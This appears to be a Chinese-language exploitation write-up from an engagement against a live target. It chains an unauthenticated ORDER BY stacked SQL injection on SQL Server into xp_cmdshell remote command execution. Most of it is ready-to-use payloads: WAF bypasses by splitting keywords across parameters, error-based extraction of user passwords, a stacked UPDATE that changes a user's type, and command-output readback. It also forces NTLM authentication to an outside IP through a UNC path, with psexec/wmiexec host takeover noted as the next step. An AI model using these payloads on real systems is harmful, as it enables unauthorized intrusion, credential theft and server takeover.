# 免鉴权 ORDER BY 堆叠注入 → xp_cmdshell RCE + 输出回读（SQL Server / sa）

## 前置条件
- 无需任何登录态（免鉴权接口）。
- sortField 与 SortType 必须同时非空，排序子句才生效。
- WAF 只拦 SELECT...FROM 连续组合，且逐参数扫描 → SELECT 部分放 sortField、FROM 部分放 SortType 即可绕过。
- WAF 全文拦 xp_cmdshell → 用 EXEC('xp'+'_'+'cmd'+'shell ...') 动态串拼接拆词穿透。
- 需 sa / sysadmin（本目标 SUSER_SNAME()=sa，IS_SRVROLEMEMBER('sysadmin')=1）。

## 1) 布尔盲注（基线）
```
GET /v1/api/organization-eba/list?ps=3&cp=1&sortField=CASE%20WHEN%20(1=1)%20THEN%20Id%20ELSE%20-Id%20END&SortType=ASC
→ 首行 Id=439817680（升序）
(1=2) → 首行 Id=445583398（降序）
```

## 2) 报错型读数据（22018 转换失败回显）
```
sortField=CASE WHEN (1=2) THEN Id ELSE CAST((SELECT Password
&SortType=FROM [UserInfo] WHERE Id=9999) AS int) END
→ HTTP500 Code 22018 「在将 nvarchar 值 '<数据>' 转换成数据类型 int 时失败」
```

## 3) 堆叠执行见证
```
sortField=Id ASC; SELECT 1/0 -- &SortType=x
→ HTTP500 Code 22012 除零错误（第二条语句真实执行）
```

## 4) 堆叠写
```
sortField=Id ASC; UPDATE [UserInfo] SET UserType=(0) WHERE Id=<id> -- &SortType=x
→ HTTP200；随后 GET /v1/api/user/detail?id=<id> 读回验证
```

## 5) OS 命令执行（关键收口）
- 逃逸形态 A：payload 含 `(` 且不包裹 → 免被方括号化。
- 拆词穿透 WAF：`EXEC('xp'+'_'+'cmd'+'shell ''<cmd>''')`
- 时间差分：`ping -n 8 127.0.0.1` vs `-n 1` → 响应时间 9.62s / 3.29s 线性对应。
- 输出回读通道：捕获表 + 跨参数拆词报错（22018）读回真实输出：
  - whoami → `nt service\mssqlserver`
  - hostname → `iZhy1pzppok1ohZ`（阿里云 ECS）
  - ipconfig → 172.26.121.248 / 192.168.32.1
  - whoami /priv → SeImpersonatePrivilege 启用、SeAssignPrimaryTokenPrivilege 禁用
  - tasklist /svc → sqlservr.exe(MSSQLSERVER)、apache2.4-php7.2、nssm，无杀软/EDR
- 文件写入执行证据：`del C:\Windows\Temp\zz7008.txt` 后 dir 回显「找不到文件」。

## 6) 附属原语：xp_fileexist UNC 强制认证
- 点分 IP 会被点号方括号化拆段 → 用十六进制 IP：`\\0xC348BF6E\share`（=195.72.191.110）→ HTTP200 执行成功。
- 验证侧 445 监听同秒收到源 IP 的 SMB1 Negotiate（"NT LM 0.12"）→ 出网确认 + UNC 强制认证原语可用（NTLMv2 → psexec/wmiexec 主机接管链待监听与破解）。

## 失败常见原因
- WAF 404/整拦：payload 里 SELECT...FROM 未拆参数；或 xp_cmdshell 未拆词。
- 500 报「无法绑定由多个部分组成的标识符」：点号触发方括号化，改不含 `.` 或含 `(` 不包裹的形态。
- 命令无回显：需先建捕获表（注意用完清理），或走 22018 报错回读。
- UPDATE/EXEC 无效果：检查 sortField/SortType 是否都非空，分号后语句才执行。

## 清理（本目标已复核）
捕获表 / 测试文件 / Ad Hoc Distributed Queries 均已回原值（ExternalId NULL 行=0、zz 表不存在、whoami 文件找不到、Ad Hoc='0|0'）。